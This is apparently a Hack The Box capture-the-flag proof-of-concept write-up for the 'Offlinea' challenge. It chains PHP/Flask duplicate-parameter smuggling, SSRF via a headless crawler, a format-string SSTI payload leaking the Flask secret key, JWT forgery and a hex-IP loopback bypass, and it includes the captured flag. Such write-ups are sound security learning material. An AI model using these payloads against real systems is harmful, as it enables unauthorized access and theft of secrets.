# Offlinea :  POC.md

## Proof of Concept

**Flag:** `HTB{7a60eb20048aae30ea03ad147671402d}`

## Prerequisites
- Python 3
- Target: `http://154.57.164.76:44722` (update `TARGET` in `exploit.py` if retargeting)
- Files: `exploit.py` (this directory)

## Steps

**1. Run the automated exploit**
```bash
cd /home/scop/Documents/htb-offlinea
python3 exploit.py
```

The script performs four trips through the headless-crawler → PDF channel:

| Trip | Target URL crawled | Purpose |
|------|-------------------|---------|
| A | `http://127.0.0.1:5000/{logify.__globals__[app].secret_key}` | Inject SSTI payload URL into SQLite `history` |
| B | `http://127.0.0.1:5000/logs` | `format()` SSTI leaks `SECRET_KEY` into PDF |
| C | *(local)* | Forge HS256 JWT `{username:'bartender','is_admin:true}` |
| D | `http://127.0.0.1:5000/bartender?token=<jwt>` | Exfiltrate `secrets` table → flag in PDF |

Each trip submits `url=<crawl-target>&url=<safe>&name=traveller&secret=something` to `/bartender.php`. PHP validates the **last** `url` (the safe internal URL); Flask receives the **first** (the attacker payload) via the raw query string.

**2. Expected output**
```
[A] injecting SSTI payload into history ...
   final=http://154.57.164.76:44722/pdfs/results-<t>.pdf bytes=10093
[B] rendering /logs via crawler to leak SECRET_KEY ...
   final=http://154.57.164.76:44722/pdfs/results-<t>.pdf bytes=16618
[*] SECRET_KEY = <hex key>
[*] forged token: eyJ...
[D] rendering /bartender with forged JWT ...
   final=http://154.57.164.76:44722/pdfs/results-<t>.pdf bytes=14264
=== FLAG === HTB{7a60eb20048aae30ea03ad147671402d}
```

## How the Smuggling Works (one-liner)
PHP checks `$_GET['url']` (last duplicate wins :  clean internal URL) but forwards raw `QUERY_STRING` to Flask, where Werkzeug returns the **first** `url` value → a `{}`-laden internal URL bypasses PHP's `preg_match('/[{}]/')` and reaches Flask, whose `is_request_safe()` trusts any IP → headless Chrome crawls internal `:5000` endpoints and PDF-prints the response → our exfil channel.

## SSTI Payload (one-liner)
```
{logify.__globals__[app].secret_key}
```
Only `logify` is bound in `.format(logify=logify)`, but subscript names resolve from app.py's module scope → `app.secret_key` leaks.

## Root Cause (one line)
SSRF smuggling (duplicate-`url` param split between PHP's last-value check and Flask's first-value read) + Flask trusting every IP + `history_1.format()` format-string SSTI resolving module globals → leak `SECRET_KEY` → forge admin JWT → read `/bartender` secrets via crawler→PDF → flag.

## ⚠️ Critical Gotcha
**Never use `http://127.0.0.1:8000/` (php -S itself) or the challenge's public IP as the "safe" URL.** PHP curls the safe URL from inside the container; php -S is single-threaded and `curl_exec` has no read timeout, so self-curling deadlocks php -S permanently. Use Flask `:5000` via hex IP literal `http://0x7f000001:5000/…` (PHP `gethostbyname()` returns the literal → not private-blocked; curl connects to loopback).
